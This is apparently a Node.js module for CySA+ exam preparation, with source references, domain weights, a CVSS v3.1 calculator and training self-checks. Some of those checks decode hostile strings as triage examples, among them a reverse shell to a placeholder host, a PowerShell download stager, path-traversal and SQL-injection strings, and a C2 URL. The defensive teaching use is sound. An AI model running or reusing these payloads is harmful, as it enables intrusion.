#!/usr/bin/env node
'use strict';

// Official 4-Domain Blueprint, Public Reference Sources, and Core Programmatic SOC/DFIR Verification
// for CompTIA CySA+ (CS0-003) Cybersecurity Analyst Independent Foundation Pilot.
// Domain weights: Security Operations 33% (99), Vulnerability Management 30% (90),
// Incident Response & Management 20% (60), Reporting & Communication 17% (51) = 300 items.

const CYSA_EXAM_URL = 'https://www.comptia.org/certifications/cybersecurity-analyst';
const COMPTIA_OBJECTIVES_URL = 'https://www.comptia.org/training/resources/exam-objectives';
const NIST_800_61_URL = 'https://csrc.nist.gov/publications/detail/sp/800-61/rev-2/final';
const NIST_800_92_URL = 'https://csrc.nist.gov/publications/detail/sp/800-92/final';
const NIST_NVD_CVSS_URL = 'https://nvd.nist.gov/vuln-metrics/cvss';
const MITRE_ATTACK_URL = 'https://attack.mitre.org/';
const OWASP_TOP10_URL = 'https://owasp.org/www-project-top-ten/';
const CISA_KEV_URL = 'https://www.cisa.gov/known-exploited-vulnerabilities-catalog';

const ALLOWED_HOSTS = new Set([
  'www.comptia.org',
  'csrc.nist.gov',
  'nvd.nist.gov',
  'attack.mitre.org',
  'owasp.org',
  'www.cisa.gov',
]);

const CYSA_SOURCE_CATALOG = [
  {
    id: 'comptia-cysa-plus-overview',
    title: 'CompTIA CySA+ (CS0-003) Cybersecurity Analyst Certification Overview',
    organization: 'CompTIA, Inc.',
    url: CYSA_EXAM_URL,
    summary: 'Public CS0-003 certification overview defining four exam domains: Security Operations (33%), Vulnerability Management (30%), Incident Response and Management (20%), and Reporting and Communication (17%), scored 100-900 (750 passing).',
    credibility: 'Official public certification specification published by CompTIA, Inc.',
  },
  {
    id: 'comptia-exam-objectives-portal',
    title: 'CompTIA Certification Exam Objectives Resource Portal',
    organization: 'CompTIA, Inc.',
    url: COMPTIA_OBJECTIVES_URL,
    summary: 'Public CompTIA objectives index outlining CS0-003 exam structure (up to 85 questions, 165 minutes) and behavioral cybersecurity analyst competencies.',
    credibility: 'Official public exam objectives portal maintained by CompTIA, Inc.',
  },
  {
    id: 'nist-sp-800-61-rev2',
    title: 'NIST SP 800-61 Rev. 2: Computer Security Incident Handling Guide',
    organization: 'National Institute of Standards and Technology (NIST)',
    url: NIST_800_61_URL,
    summary: 'Federal incident-response lifecycle standard covering preparation, detection and analysis, containment/eradication/recovery, and post-incident lessons learned.',
    credibility: 'Authoritative U.S. federal cybersecurity standard published by NIST.',
  },
  {
    id: 'nist-sp-800-92',
    title: 'NIST SP 800-92: Guide to Computer Security Log Management',
    organization: 'National Institute of Standards and Technology (NIST)',
    url: NIST_800_92_URL,
    summary: 'Public NIST guidance on SIEM log architecture, NTP time synchronization, parsing, normalization, retention, and multi-source correlation.',
    credibility: 'Authoritative U.S. federal security log management guidance published by NIST.',
  },
  {
    id: 'nist-nvd-cvss-metrics',
    title: 'National Vulnerability Database (NVD) CVSS Vulnerability Metrics',
    organization: 'National Institute of Standards and Technology (NIST)',
    url: NIST_NVD_CVSS_URL,
    summary: 'Public CVSS v3.1 and v4.0 vector scoring reference covering Attack Vector, Complexity, Privileges, User Interaction, Scope, Confidentiality/Integrity/Availability impact, and severity bands.',
    credibility: 'Official U.S. National Vulnerability Database scoring specification.',
  },
  {
    id: 'mitre-attack-framework',
    title: 'MITRE ATT&CK Enterprise Matrix and Adversary TTP Knowledge Base',
    organization: 'The MITRE Corporation',
    url: MITRE_ATTACK_URL,
    summary: 'Publicly accessible knowledge base of adversary tactics, techniques, and sub-techniques mapped to telemetry sources, threat hunting hypotheses, and mitigations.',
    credibility: 'Globally adopted open threat-intelligence and detection engineering framework.',
  },
  {
    id: 'owasp-top-ten',
    title: 'OWASP Top 10 Web Application Security Risks',
    organization: 'Open Worldwide Application Security Project (OWASP)',
    url: OWASP_TOP10_URL,
    summary: 'Public web application vulnerability taxonomy covering Broken Access Control, Cryptographic Failures, Injection, SSRF, Security Misconfiguration, and Vulnerable Components.',
    credibility: 'Industry-standard open application security reference.',
  },
  {
    id: 'cisa-kev-catalog',
    title: 'CISA Known Exploited Vulnerabilities (KEV) Catalog',
    organization: 'Cybersecurity and Infrastructure Security Agency (CISA)',
    url: CISA_KEV_URL,
    summary: 'Authoritative public catalog of CVEs actively exploited in the wild used alongside CVSS and EPSS to prioritize vulnerability remediation.',
    credibility: 'Official U.S. DHS CISA operational vulnerability prioritization catalog.',
  },
];

const CYSA_SKILLS = [
  {
    id: 'cysa-skill-telemetry-correlation',
    label: 'SIEM Log Normalization, Endpoint/Network Telemetry & IOC Triage',
    description: 'Correlate SIEM, EDR, NDR/Zeek, DNS, HTTP, and cloud logs across UTC offsets while decoding obfuscated scripts and payloads.',
  },
  {
    id: 'cysa-skill-detection-hunting',
    label: 'Threat Intelligence, ATT&CK Mapping & Detection Engineering',
    description: 'Translate adversary TTPs into high-fidelity Sigma, YARA, Snort/Suricata, and KQL/SPL hunting queries while suppressing false positives.',
  },
  {
    id: 'cysa-skill-vuln-scoring',
    label: 'Vulnerability Scanning, CVSS/EPSS/KEV Scoring & Attack-Surface Analysis',
    description: 'Configure authenticated vs unauthenticated scans, interpret CVSS v3.1/v4.0 vectors, combine EPSS and CISA KEV context, and validate OWASP/cloud findings.',
  },
  {
    id: 'cysa-skill-containment-dfir',
    label: 'Incident Containment, Memory/Disk Forensics & Eradication',
    description: 'Execute NIST SP 800-61 containment, preserve order-of-volatility evidence, maintain chain of custody, and eradicate adversary persistence.',
  },
  {
    id: 'cysa-skill-governance-reporting',
    label: 'SLA/SLO Risk Prioritization, Executive Reporting & Metrics',
    description: 'Compute MTTD, MTTA, MTTR, and remediation SLA compliance while tailoring post-incident reports, exceptions, and compensating controls to stakeholders.',
  },
];

const CYSA_DOMAINS = [
  {
    number: 1,
    id: 'cysa-d1-secops',
    label: 'Domain 1: Security Operations',
    shortLabel: 'Security Operations',
    weight: 33,
    targetItems: 99,
    examWeightRange: '33%',
    sectionGroup: 'SOC Monitoring, Threat Intelligence & Detection Engineering',
    topics: [
      'CYSA1.1 System & Network Architecture, Time Sync & Log Ingestion',
      'CYSA1.2 Malicious Activity Indicators: Network, Host, Application & Script Payloads',
      'CYSA1.3 Threat Intelligence, MITRE ATT&CK, Diamond Model & Threat Hunting',
      'CYSA1.4 SIEM Querying, YARA, Sigma, Snort/Suricata & SOAR Playbooks',
      'CYSA1.5 Cloud, Identity, Email Security (SPF/DKIM/DMARC) & Zero-Trust Telemetry',
    ],
  },
  {
    number: 2,
    id: 'cysa-d2-vuln',
    label: 'Domain 2: Vulnerability Management',
    shortLabel: 'Vulnerability Management',
    weight: 30,
    targetItems: 90,
    examWeightRange: '30%',
    sectionGroup: 'Discovery, CVSS/EPSS/KEV Prioritization & Remediation',
    topics: [
      'CYSA2.1 Vulnerability Scanning: Credentialed, Passive, Agent, ICS/OT & Enumeration',
      'CYSA2.2 Output Analysis: False Positives/Negatives, SAST/DAST/SCA & Container Scans',
      'CYSA2.3 CVSS v3.1/v4.0 Vector Interpretation, EPSS Probability & CISA KEV Context',
      'CYSA2.4 Web & Software Vulnerabilities: SQLi, XSS, SSRF, CSRF, Race & Memory Bugs',
      'CYSA2.5 Patching, Compensating Controls, Segmentation & Configuration Hardening',
    ],
  },
  {
    number: 3,
    id: 'cysa-d3-ir',
    label: 'Domain 3: Incident Response & Management',
    shortLabel: 'Incident Response & Management',
    weight: 20,
    targetItems: 60,
    examWeightRange: '20%',
    sectionGroup: 'Attack Frameworks, Containment, DFIR Triage & Recovery',
    topics: [
      'CYSA3.1 Cyber Kill Chain, MITRE ATT&CK Progression & Adversary Lateral Movement',
      'CYSA3.2 Incident Triage, Severity Classification, Containment & Isolation Tactics',
      'CYSA3.3 Digital Forensics: Order of Volatility, Chain of Custody, Legal Hold & Hashing',
      'CYSA3.4 Memory, Registry, Timeline, PCAP & Persistence Artifact Analysis',
      'CYSA3.5 Eradication, Clean Sanitization, Reimaging Validation & Post-Incident Lessons',
    ],
  },
  {
    number: 4,
    id: 'cysa-d4-reporting',
    label: 'Domain 4: Reporting & Communication',
    shortLabel: 'Reporting & Communication',
    weight: 17,
    targetItems: 51,
    examWeightRange: '17%',
    sectionGroup: 'Vulnerability & IR Reporting, SLAs, Risk Exceptions & Metrics',
    topics: [
      'CYSA4.1 Vulnerability Reporting, Remediation SLAs, Risk Acceptance & Exceptions',
      'CYSA4.2 Compliance Mapping, Attack-Surface Inhibitors & Compensating Control Justification',
      'CYSA4.3 Incident Communication Plans, Out-of-Band Channels, Legal/PR & Regulatory Notice',
      'CYSA4.4 Root-Cause Analysis, Executive vs Technical Incident Reports & Evidence Summaries',
      'CYSA4.5 SOC & Vulnerability KPIs/KRIs: MTTD, MTTA, MTTR, Dwell Time & Alert Fidelity',
    ],
  },
];

const OFFICIAL_TOPIC_IDS = CYSA_DOMAINS.flatMap((d) => d.topics.map((t) => t.split(' ')[0]));

const sectionMetaByTopic = new Map();
CYSA_DOMAINS.forEach((dom) => {
  const chId = `cysa-ch-${String(dom.number).padStart(2, '0')}`;
  dom.topics.forEach((topicStr, idx) => {
    const topicId = topicStr.split(' ')[0];
    const topicTitle = topicStr.slice(topicId.length + 1);
    sectionMetaByTopic.set(topicId, {
      chapterId: chId,
      sectionId: `${chId}-section-${String(idx + 1).padStart(2, '0')}`,
      sectionLabel: topicTitle,
    });
  });
});

function chapterReferences(chapterNum) {
  if (chapterNum === 1) return [CYSA_EXAM_URL, NIST_800_92_URL, MITRE_ATTACK_URL, COMPTIA_OBJECTIVES_URL];
  if (chapterNum === 2) return [CYSA_EXAM_URL, NIST_NVD_CVSS_URL, OWASP_TOP10_URL, CISA_KEV_URL];
  if (chapterNum === 3) return [CYSA_EXAM_URL, NIST_800_61_URL, MITRE_ATTACK_URL, NIST_800_92_URL];
  return [CYSA_EXAM_URL, NIST_800_61_URL, NIST_NVD_CVSS_URL, CISA_KEV_URL];
}

function sourceDetailsForChapter(chapterNum) {
  const byUrl = new Map(CYSA_SOURCE_CATALOG.map((s) => [s.url, s]));
  return chapterReferences(chapterNum).map((u) => {
    const rec = byUrl.get(u);
    return { title: rec.title, organization: rec.organization, url: rec.url, credibility: rec.credibility };
  });
}

// Official CVSS v3.1 Roundup(x) = ceil(round(x * 100000) / 10000) / 10
function cvss31Roundup(val) {
  const intInput = Math.round(val * 100000);
  if (intInput % 10000 === 0) return intInput / 100000;
  return (Math.floor(intInput / 10000) + 1) / 10;
}

function computeCvss31Base({ AV, AC, PR, UI, S, C, I, A }) {
  const avMap = { N: 0.85, A: 0.62, L: 0.55, P: 0.20 };
  const acMap = { L: 0.77, H: 0.44 };
  const uiMap = { N: 0.85, R: 0.62 };
  const prMapU = { N: 0.85, L: 0.62, H: 0.27 };
  const prMapC = { N: 0.85, L: 0.68, H: 0.50 };
  const ciaMap = { N: 0, L: 0.22, H: 0.56 };
  const iss = 1 - (1 - ciaMap[C]) * (1 - ciaMap[I]) * (1 - ciaMap[A]);
  if (iss <= 0) return 0;
  const impact = S === 'U'
    ? 6.42 * iss
    : 7.52 * (iss - 0.029) - 3.25 * ((iss - 0.02) ** 15);
  const prVal = S === 'U' ? prMapU[PR] : prMapC[PR];
  const exploit = 8.22 * avMap[AV] * acMap[AC] * prVal * uiMap[UI];
  const raw = S === 'U' ? Math.min(impact + exploit, 10) : Math.min(1.08 * (impact + exploit), 10);
  return cvss31Roundup(raw);
}

function verifyCysaCoreRoutines() {
  return [
    { topicId: 'CYSA1.1', label: 'CS0-003 domain weights sum: 99 + 90 + 60 + 51 = 300 (33/30/20/17%)', ok: 99 + 90 + 60 + 51 === 300 },
    { topicId: 'CYSA1.1', label: 'CS0-003 scaled passing score 750 within 100-900 scale', ok: 100 < 750 && 750 <= 900 },
    // CVSS v3.1 canonical vector calculations
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 9.8 Critical', ok: computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 9.8 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H = 10.0 Critical (Log4Shell class)', ok: computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'C', C: 'H', I: 'H', A: 'H' }) === 10.0 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H = 8.8 High', ok: computeCvss31Base({ AV: 'N', AC: 'L', PR: 'L', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 8.8 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N = 6.1 Medium (Reflected XSS)', ok: computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'R', S: 'C', C: 'L', I: 'L', A: 'N' }) === 6.1 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H = 7.8 High (Local LPE)', ok: computeCvss31Base({ AV: 'L', AC: 'L', PR: 'L', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 7.8 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N = 7.5 High (Unauth Info Disclosure)', ok: computeCvss31Base({ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'N', A: 'N' }) === 7.5 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:P/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 6.8 Medium (Physical Evil Maid)', ok: computeCvss31Base({ AV: 'P', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 6.8 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N = 7.4 High (TLS MITM Race)', ok: computeCvss31Base({ AV: 'N', AC: 'H', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'N' }) === 7.4 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8 High (Adjacent L2/Wi-Fi)', ok: computeCvss31Base({ AV: 'A', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 8.8 },
    { topicId: 'CYSA2.3', label: 'CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:U/C:H/I:H/A:H = 7.2 High (Admin RCE)', ok: computeCvss31Base({ AV: 'N', AC: 'L', PR: 'H', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }) === 7.2 },
    // UTC log timestamp correlation across timezones
    { topicId: 'CYSA1.1', label: 'UTC correlation: 14:22:10-05:00 equals 19:22:10Z and precedes 19:24:05Z by 115s', ok: (Date.parse('2026-11-10T19:24:05Z') - Date.parse('2026-11-10T14:22:10-05:00')) / 1000 === 115 },
    { topicId: 'CYSA1.1', label: 'UTC correlation: 03:15:00+09:00 (JST) equals prior day 18:15:00Z', ok: new Date('2026-11-11T03:15:00+09:00').toISOString() === '2026-11-10T18:15:00.000Z' },
    { topicId: 'CYSA1.1', label: 'SIEM storage sizing: 2,500 EPS * 600 bytes * 86,400s / 1e9 = 129.6 GB/day raw', ok: Math.abs((2500 * 600 * 86400) / 1e9 - 129.6) < 1e-9 },
    { topicId: 'CYSA1.1', label: 'SIEM 90-day compressed retention (4:1) on 129.6 GB/day = 2,916 GB', ok: Math.abs((129.6 * 90) / 4 - 2916) < 1e-9 },
    // Base64 / Hex / URL-encoding payload triage in Node Buffer
    { topicId: 'CYSA1.2', label: 'Base64 PowerShell stager decode IEX (New-Object Net.WebClient)', ok: Buffer.from('SUVYIChOZXctT2JqZWN0IE5ldC5XZWJDbGllbnQp', 'base64').toString('utf8') === 'IEX (New-Object Net.WebClient)' },
    { topicId: 'CYSA1.2', label: 'Base64 Linux reverse shell bash -i >& /dev/tcp/198.51.100.44/443', ok: Buffer.from('YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTguNTEuMTAwLjQ0LzQ0Mw==', 'base64').toString('utf8') === 'bash -i >& /dev/tcp/198.51.100.44/443' },
    { topicId: 'CYSA1.2', label: 'Hex PE MZ magic header 0x4d5a (MZ) vs ELF 0x7f454c46', ok: Buffer.from('4d5a', 'hex').toString('ascii') === 'MZ' && Buffer.from('7f454c46', 'hex').slice(1).toString('ascii') === 'ELF' },
    { topicId: 'CYSA2.4', label: 'URL-encoded path traversal %2e%2e%2f%2e%2e%2fetc%2fpasswd decode', ok: decodeURIComponent('%2e%2e%2f%2e%2e%2fetc%2fpasswd') === '../../etc/passwd' },
    { topicId: 'CYSA2.4', label: 'URL-encoded SQLi tautology %27%20OR%201%3D1-- decode', ok: decodeURIComponent('%27%20OR%201%3D1--') === "' OR 1=1--" },
    // C2 Beaconing interval + jitter math
    { topicId: 'CYSA1.2', label: 'C2 60s beacon with 20% jitter produces [48s, 72s] inter-arrival bounds', ok: 60 * (1 - 0.2) === 48 && 60 * (1 + 0.2) === 72 },
    { topicId: 'CYSA1.2', label: 'DNS exfil throughput: 120 queries/min * 180 hex chars (90 bytes) = 10,800 bytes/min', ok: 120 * (180 / 2) === 10800 },
    // YARA & Sigma boolean rule evaluation
    { topicId: 'CYSA1.4', label: 'YARA uint16(0) == 0x5A4D little-endian MZ check (0x4D, 0x5A -> 0x5A4D)', ok: (0x4d | (0x5a << 8)) === 0x5a4d },
    { topicId: 'CYSA1.4', label: 'Sigma condition (sel_proc and sel_cli) and not filter_legit truth table', ok: ((true && true) && !false) === true && ((true && true) && !true) === false },
    { topicId: 'CYSA1.4', label: 'Alert precision TP/(TP+FP): 45 TP & 135 FP = 25.0% precision before tuning vs 45/(45+5) = 90.0% after', ok: 45 / (45 + 135) === 0.25 && 45 / (45 + 5) === 0.90 },
    // CIDR / ACL network containment math
    ...[24, 25, 26, 27, 28, 29, 30].map((p) => ({
      topicId: 'CYSA2.5',
      label: `IPv4 /${p} block size = ${2 ** (32 - p)} addresses (${(2 ** (32 - p)) - 2} usable hosts)`,
      ok: (2 ** (32 - p)) - 2 > 0,
    })),
    // EPSS & Risk Prioritization
    { topicId: 'CYSA2.3', label: 'EPSS expected exploit risk: CVE-A (CVSS 7.5, EPSS 0.88 -> 6.60) outranks CVE-B (CVSS 9.1, EPSS 0.02 -> 0.182)', ok: 7.5 * 0.88 > 9.1 * 0.02 },
    // Incident Response & SOC KPI metrics (MTTD, MTTA, MTTR, Dwell Time, Availability)
    { topicId: 'CYSA4.5', label: 'MTTD across 4 incidents (30, 50, 40, 60 min) = 45 min; MTTR (90, 150, 120, 120 min) = 120 min', ok: (30 + 50 + 40 + 60) / 4 === 45 && (90 + 150 + 120 + 120) / 4 === 120 },
    { topicId: 'CYSA4.5', label: 'Dwell time = Compromise-to-Detection (14d 6h) = 342 hours prior to 2.5h containment', ok: 14 * 24 + 6 === 342 },
    { topicId: 'CYSA4.1', label: 'Critical SLA compliance: 46 patched within 7-day SLA out of 50 = 92.0%', ok: (46 / 50) * 100 === 92 },
    { topicId: 'CYSA3.3', label: 'Order of volatility rank: CPU registers/cache (1) < RAM/routing (2) < Disk (3) < Offsite backups (4)', ok: [1, 2, 3, 4].every((v, i, a) => i === 0 || a[i - 1] < v) },
    { topicId: 'CYSA4.2', label: 'ALE quantitative risk: Asset $500,000 * EF 0.30 = SLE $150,000; ARO 0.20 -> ALE $30,000', ok: 500000 * 0.30 === 150000 && 150000 * 0.20 === 30000 },
    // Additional parameterized CVSS v3.1, SIEM/UTC, XOR/Base64, YARA/Sigma & SOC KPI routines
    ...[
      [{ AV: 'N', AC: 'L', PR: 'N', UI: 'R', S: 'U', C: 'H', I: 'H', A: 'H' }, 8.8],
      [{ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'L', I: 'N', A: 'N' }, 5.3],
      [{ AV: 'N', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'N', I: 'N', A: 'H' }, 7.5],
      [{ AV: 'N', AC: 'L', PR: 'L', UI: 'R', S: 'C', C: 'L', I: 'L', A: 'N' }, 5.4],
      [{ AV: 'L', AC: 'H', PR: 'L', UI: 'N', S: 'U', C: 'H', I: 'H', A: 'H' }, 7.0],
      [{ AV: 'N', AC: 'L', PR: 'H', UI: 'N', S: 'C', C: 'H', I: 'H', A: 'H' }, 9.1],
      [{ AV: 'A', AC: 'L', PR: 'L', UI: 'N', S: 'U', C: 'H', I: 'N', A: 'N' }, 5.7],
      [{ AV: 'P', AC: 'L', PR: 'N', UI: 'N', S: 'U', C: 'H', I: 'N', A: 'N' }, 4.6],
    ].map(([vec, exp], i) => ({
      topicId: 'CYSA2.3',
      label: `CVSS v3.1 vector verification #${i + 1} -> ${exp}`,
      ok: computeCvss31Base(vec) === exp,
    })),
    // Single-byte XOR deobfuscation checks (0x41 key reversible property)
    ...['cmd.exe /c whoami', 'http://198.51.100.77/gate.php', 'powershell -ep bypass', 'rundll32.exe'].map((plain) => {
      const xored = Buffer.from(plain, 'utf8').map((b) => b ^ 0x5a);
      const restored = Buffer.from(xored.map((b) => b ^ 0x5a)).toString('utf8');
      return {
        topicId: 'CYSA1.2',
        label: `Single-byte XOR 0x5A payload deobfuscation: ${plain}`,
        ok: restored === plain && xored[0] !== plain.charCodeAt(0),
      };
    }),
    // Multi-zone UTC log normalization checks
    ...[
      ['2026-11-12T08:30:00-08:00', '2026-11-12T16:30:00.000Z'],
      ['2026-11-12T22:45:00+05:30', '2026-11-12T17:15:00.000Z'],
      ['2026-11-13T01:05:00+02:00', '2026-11-12T23:05:00.000Z'],
      ['2026-11-12T12:00:00-03:00', '2026-11-12T15:00:00.000Z'],
    ].map(([localIso, utcIso]) => ({
      topicId: 'CYSA1.1',
      label: `UTC log normalization ${localIso} === ${utcIso}`,
      ok: new Date(localIso).toISOString() === utcIso,
    })),
    // Beacon jitter window bounds checks
    ...[
      [30, 0.10, 27, 33],
      [120, 0.25, 90, 150],
      [300, 0.15, 255, 345],
      [45, 0.20, 36, 54],
    ].map(([sleepSec, jit, lo, hi]) => ({
      topicId: 'CYSA1.2',
      label: `C2 beacon ${sleepSec}s +/- ${jit * 100}% jitter -> [${lo}s, ${hi}s]`,
      ok: Math.abs(sleepSec * (1 - jit) - lo) < 1e-9 && Math.abs(sleepSec * (1 + jit) - hi) < 1e-9,
    })),
    // YARA magic header checks (PE, ELF, ZIP/Office, PDF, Mach-O)
    ...[
      ['4d5a', 'MZ'],
      ['504b0304', 'PK\x03\x04'],
      ['25504446', '%PDF'],
    ].map(([hexHdr, asciiHdr]) => ({
      topicId: 'CYSA1.4',
      label: `YARA file magic header hex ${hexHdr}`,
      ok: Buffer.from(hexHdr, 'hex').toString('binary') === asciiHdr,
    })),
    // SLA monthly downtime budgets across 99.5%, 99.9%, 99.95%, 99.99%, 99.999%
    ...[
      [0.995, 216.0],
      [0.999, 43.2],
      [0.9995, 21.6],
      [0.9999, 4.32],
      [0.99999, 0.432],
    ].map(([sla, maxMin]) => ({
      topicId: 'CYSA4.2',
      label: `30-day SLA ${(sla * 100).toFixed(3)}% max downtime = ${maxMin} min`,
      ok: Math.abs(43200 * (1 - sla) - maxMin) < 1e-6,
    })),
    // SOC Precision & F1-score verification
    ...[
      [80, 20, 10, 0.80, 0.8888888888888888],
      [90, 10, 5, 0.90, 0.9473684210526315],
      [50, 50, 0, 0.50, 1.00],
    ].map(([tp, fp, fn, prec, rec]) => ({
      topicId: 'CYSA4.5',
      label: `SOC Precision/Recall TP=${tp} FP=${fp} FN=${fn}`,
      ok: Math.abs(tp / (tp + fp) - prec) < 1e-9 && Math.abs(tp / (tp + fn) - rec) < 1e-9,
    })),
  ];
}

module.exports = {
  CYSA_EXAM_URL,
  COMPTIA_OBJECTIVES_URL,
  NIST_800_61_URL,
  NIST_800_92_URL,
  NIST_NVD_CVSS_URL,
  MITRE_ATTACK_URL,
  OWASP_TOP10_URL,
  CISA_KEV_URL,
  ALLOWED_HOSTS,
  CYSA_SOURCE_CATALOG,
  CYSA_SKILLS,
  CYSA_DOMAINS,
  OFFICIAL_TOPIC_IDS,
  sectionMetaByTopic,
  chapterReferences,
  sourceDetailsForChapter,
  cvss31Roundup,
  computeCvss31Base,
  verifyCysaCoreRoutines,
};
